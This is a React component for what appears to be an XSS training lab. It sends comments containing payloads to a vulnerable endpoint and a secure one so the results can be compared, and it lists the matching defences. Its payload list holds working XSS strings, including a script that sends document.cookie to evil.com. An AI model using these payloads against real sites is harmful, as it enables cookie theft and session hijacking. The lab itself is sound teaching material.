import React, { useState, useEffect } from "react";
import axios from "axios";
import LabShell from "./LabShell";

export default function XSSLab() {
  const [author, setAuthor] = useState("");
  const [content, setContent] = useState("");
  const [comments, setComments] = useState([]);
  const [vulnRes, setVulnRes] = useState(null);
  const [secureRes, setSecureRes] = useState(null);

  const payloads = [
    { label: "Script alert", v: "<script>alert('XSS pwned!')</script>" },
    { label: "IMG onerror", v: "<img src=x onerror=\"alert(document.cookie)\">" },
    { label: "SVG onload",  v: "<svg onload=alert(1)>" },
    { label: "Cookie steal", v: "<script>fetch('http://evil.com?c='+document.cookie)</script>" },
    { label: "Iframe inject", v: "<iframe src='http://evil.com'></iframe>" },
  ];

  const loadComments = async () => {
    try {
      const { data } = await axios.get("/api/xss/comments");
      setComments(data.comments || []);
    } catch {}
  };

  useEffect(() => { loadComments(); }, []);

  const post = async (secure) => {
    try {
      const { data } = await axios.post(
        secure ? "/api/xss/comment/secure" : "/api/xss/comment/vulnerable",
        { author: author || "Attacker", content }
      );
      if (secure) setSecureRes(data); else setVulnRes(data);
      loadComments();
    } catch(e) {
      const d = e.response?.data;
      if (secure) setSecureRes(d); else setVulnRes(d);
    }
  };

  return (
    <LabShell
      module="3" title="Cross-Site Scripting (XSS)" color="#f97316"
      owasp="OWASP A03:2021 — XSS"
      description="XSS injects malicious scripts into web pages viewed by other users. Stored XSS saves the payload in the database; reflected XSS echoes it in the response. Both can steal cookies, hijack sessions, or redirect users."
      attacks={["<script>alert()</script> — basic script injection","IMG onerror event handler","SVG with onload attribute","Fetch to attacker server to steal cookies","DOM manipulation to redirect users"]}
      defenses={["HTML output encoding (&lt; &gt; &amp;)","XSS pattern detection on input","Content-Security-Policy header (no inline scripts)","Joi max-length validation","HttpOnly cookies (prevent JS cookie access)"]}
    >
      <div style={s.payloads}>
        <div style={s.label}>⚡ XSS Payloads</div>
        <div style={{ display: "flex", gap: "8px", flexWrap: "wrap" }}>
          {payloads.map((p, i) => (
            <button key={i} style={s.payloadBtn} onClick={() => setContent(p.v)}>{p.label}</button>
          ))}
        </div>
      </div>

      <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr 1fr", gap: "12px", marginBottom: "20px" }}>
        <input style={s.input} placeholder="Author" value={author} onChange={e => setAuthor(e.target.value)} />
        <input style={{ ...s.input, gridColumn: "2/-1" }} placeholder="Comment content (paste a payload above)" value={content} onChange={e => setContent(e.target.value)} />
      </div>

      <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: "16px", marginBottom: "20px" }}>
        <div>
          <button style={s.dangerBtn} onClick={() => post(false)}>Submit to VULNERABLE</button>
          {vulnRes && <ResultBox data={vulnRes} isVuln />}
        </div>
        <div>
          <button style={s.secureBtn} onClick={() => post(true)}>Submit to SECURE</button>
          {secureRes && <ResultBox data={secureRes} />}
        </div>
      </div>

      <div style={s.section}>
        <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center" }}>
          <div style={s.label}>💬 Comment Feed (last 10)</div>
          <button style={s.refreshBtn} onClick={loadComments}>↻ Refresh</button>
        </div>
        <div style={{ marginTop: "10px" }}>
          {comments.slice(0, 10).map((c, i) => (
            <div key={i} style={{
              padding: "10px 14px", marginBottom: "6px", borderRadius: "6px",
              background: c.isXSS ? "#2d0a0a" : "#0d1117",
              border: `1px solid ${c.isXSS ? "#991b1b" : "#1e2d3d"}`,
            }}>
              <div style={{ display: "flex", justifyContent: "space-between" }}>
                <span style={{ color: "#38bdf8", fontSize: "12px" }}>{c.author}</span>
                {c.isXSS && <span style={{ color: "#f87171", fontSize: "11px" }}>⚠️ XSS payload stored!</span>}
              </div>
              <div style={{ color: "#94a3b8", fontSize: "12px", marginTop: "4px", fontFamily: "monospace", wordBreak: "break-all" }}>
                {c.content}
              </div>
            </div>
          ))}
          {comments.length === 0 && <div style={{ color: "#334155", fontSize: "12px" }}>No comments yet — post some payloads!</div>}
        </div>
      </div>
    </LabShell>
  );
}

function ResultBox({ data, isVuln }) {
  return (
    <div style={{ marginTop: "10px", padding: "12px", borderRadius: "6px", background: "#0d1117", border: `1px solid ${isVuln && !data?.blocked ? "#991b1b" : "#166534"}` }}>
      {isVuln && !data?.blocked && <div style={{ color: "#f87171", fontWeight: "bold", marginBottom: "4px" }}>⚠️ XSS Stored Unblocked!</div>}
      {data?.blocked && <div style={{ color: "#86efac", fontWeight: "bold", marginBottom: "4px" }}>🛡️ Blocked: {data.reason}</div>}
      <pre style={{ color: "#64748b", fontSize: "11px", margin: 0, overflow: "auto", maxHeight: "150px" }}>
        {JSON.stringify(data, null, 2)}
      </pre>
    </div>
  );
}

const s = {
  section: { marginBottom: "20px" },
  label: { color: "#94a3b8", fontSize: "12px", fontWeight: "bold", marginBottom: "8px" },
  payloads: { marginBottom: "16px" },
  payloadBtn: { background: "#1e2d3d", border: "1px solid #334155", color: "#f59e0b", padding: "5px 10px", borderRadius: "4px", cursor: "pointer", fontSize: "11px", fontFamily: "monospace" },
  input: { width: "100%", background: "#1e2d3d", border: "1px solid #334155", borderRadius: "4px", padding: "8px 12px", color: "#e2e8f0", fontSize: "12px", marginBottom: "0", outline: "none", fontFamily: "monospace" },
  dangerBtn: { width: "100%", background: "#7f1d1d", color: "#fca5a5", border: "1px solid #991b1b", padding: "8px 16px", borderRadius: "4px", cursor: "pointer", fontSize: "13px" },
  secureBtn: { width: "100%", background: "#052e16", color: "#86efac", border: "1px solid #166534", padding: "8px 16px", borderRadius: "4px", cursor: "pointer", fontSize: "13px" },
  refreshBtn: { background: "transparent", border: "1px solid #334155", color: "#64748b", padding: "4px 10px", borderRadius: "4px", cursor: "pointer", fontSize: "11px" },
};
